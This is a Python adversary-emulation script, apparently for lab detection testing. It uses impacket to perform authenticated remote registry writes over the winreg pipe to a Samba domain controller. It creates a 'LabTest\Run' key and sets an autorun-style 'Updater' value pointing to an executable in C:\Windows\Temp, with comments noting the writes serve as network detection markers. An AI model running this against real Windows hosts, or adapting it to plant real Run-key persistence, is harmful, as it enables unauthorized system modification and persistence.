#!/usr/bin/env python3
# T1112 Modify Registry (MS-RRP / WINREG) using impacket's rrp client library directly, because
# impacket reg.py 'add' aborts on a Samba DC when the target key path is absent (it only OpenKeys,
# never creating). This sends the remote-registry WRITE requests that 'reg add' would make on a
# Windows host: OpenLocalMachine (opnum 2), BaseRegCreateKey (opnum 6) and BaseRegSetValue
# (opnum 22). Samba rejects the writes; the request PDUs on the wire are the detection markers.
# Upstream: impacket/examples/reg.py and impacket/dcerpc/v5/rrp.py (hBaseRegCreateKey/hBaseRegSetValue).
import sys, logging
from impacket.dcerpc.v5 import transport, rrp
from impacket.dcerpc.v5.rpcrt import RPC_C_AUTHN_LEVEL_PKT_PRIVACY, DCERPCException

def main():
    dc_ip, realm, user, pw = sys.argv[1], sys.argv[2], sys.argv[3], sys.argv[4]
    sb = r"ncacn_np:%s[\pipe\winreg]" % dc_ip
    rpc = transport.DCERPCTransportFactory(sb)
    rpc.set_credentials(user, pw, realm, "", "", None)
    dce = rpc.get_dce_rpc()
    dce.set_auth_level(RPC_C_AUTHN_LEVEL_PKT_PRIVACY)
    dce.connect()
    dce.bind(rrp.MSRPC_UUID_RRP)
    print("[winreg] WINREG (MS-RRP) bind OK")
    hRoot = rrp.hOpenLocalMachine(dce)["phKey"]   # opnum 2
    print("[winreg] OpenLocalMachine OK (HKLM handle)")
    hKey = hRoot
    try:   # opnum 6: create the Run key (reg add would create the path on Windows)
        resp = rrp.hBaseRegCreateKey(dce, hRoot, "SOFTWARE\\LabTest\\Run\x00")
        hKey = resp["phkResult"]
        print("[winreg] BaseRegCreateKey (opnum 6) OK")
    except Exception as e:
        print("[winreg] BaseRegCreateKey (opnum 6) request sent; server note:", repr(e))
    try:   # opnum 22: set the autorun value (the Modify Registry write marker)
        rrp.hBaseRegSetValue(dce, hKey, "Updater\x00", rrp.REG_SZ, "C:\\Windows\\Temp\\u.exe\x00")
        print("[winreg] BaseRegSetValue (opnum 22) OK")
    except DCERPCException as e:
        print("[winreg] BaseRegSetValue (opnum 22) request sent; server rejected:", repr(e))
    except Exception as e:
        print("[winreg] BaseRegSetValue (opnum 22) request sent; note:", repr(e))

if __name__ == "__main__":
    logging.disable(logging.CRITICAL)
    try:
        main()
    except Exception as e:
        print("[winreg] error:", repr(e)); sys.exit(0)
